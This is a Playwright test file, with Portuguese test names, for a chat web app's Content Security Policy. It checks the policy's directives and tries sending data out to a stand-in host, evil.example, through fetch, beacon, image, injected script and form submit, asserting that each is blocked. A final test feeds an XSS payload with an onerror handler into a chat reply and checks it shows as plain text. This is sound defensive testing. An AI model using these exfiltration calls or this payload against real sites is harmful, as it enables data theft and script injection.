import { expect, test } from "./fixtures";

test("a política de conteúdo vale para a página inteira, sem nenhuma violação", async ({
  page,
  api,
  copy,
  home,
}) => {
  const violations: string[] = [];
  page.on("console", (message) => {
    if (message.type() === "error" && /Content Security Policy/i.test(message.text())) {
      violations.push(message.text());
    }
  });

  const response = await page.goto(home);
  const policy = response!.headers()["content-security-policy"];
  for (const directive of [
    "default-src 'self'",
    "connect-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
    "script-src-attr 'none'",
  ]) {
    expect(policy.split("; ")).toContain(directive);
  }
  expect(policy).not.toContain("unsafe-eval");

  await page.getByRole("button", { name: /Maria Helena Santos/ }).click();
  await page.getByRole("button", { name: copy.chips.consultar_limite.label }).first().click();
  await expect(page.getByRole("log")).toContainText(/R\$\s500/);
  const other = api.locale === "en" ? /^PT/ : /^EN/;
  await page.getByRole("banner").getByRole("link", { name: other }).click();
  await expect(page).not.toHaveURL(new RegExp(`${home}$`));
  expect(violations).toEqual([]);
});

test("fetch, beacon, imagem, formulário e script de fora são barrados", async ({
  page,
  context,
  home,
}) => {
  // Navegar para outro endereço fica de fora: nenhuma diretiva impede (ver next.config.mjs).
  const escaped: string[] = [];
  await context.route("https://evil.example/**", (route) => {
    escaped.push(route.request().url());
    return route.fulfill({ body: "ok", headers: { "Access-Control-Allow-Origin": "*" } });
  });
  await page.goto(home);

  const blocked = await page.evaluate(async () => {
    const violations: string[] = [];
    document.addEventListener("securitypolicyviolation", (event) =>
      violations.push(event.effectiveDirective)
    );
    await fetch("https://evil.example/fetch").catch(() => {});
    navigator.sendBeacon("https://evil.example/beacon", "s");
    new Image().src = "https://evil.example/image";
    const script = Object.assign(document.createElement("script"), {
      src: "https://evil.example/script.js",
    });
    const form = Object.assign(document.createElement("form"), {
      action: "https://evil.example/form",
    });
    document.body.append(script, form);
    form.submit();
    await new Promise((resolve) => setTimeout(resolve, 200));
    return violations.sort();
  });

  expect(blocked).toEqual(["connect-src", "connect-src", "form-action", "img-src", "script-src-elem"]);
  expect(escaped).toEqual([]);
});

test("marcação dentro de uma resposta aparece como texto", async ({ page, api, copy, home }) => {
  const message = '<img src=x onerror="document.title=\'x\'"> <a href="//evil.example">link</a>';
  await api.reply("unified/chat", api.signedIn({ message }));
  await page.goto(home);
  const field = page.getByRole("textbox", { name: copy.composer.label });
  await field.fill("oi");
  await field.press("Enter");
  await expect(page.getByRole("log")).toContainText(message);
  await expect(page.getByRole("log").locator("img, a")).toHaveCount(0);
});
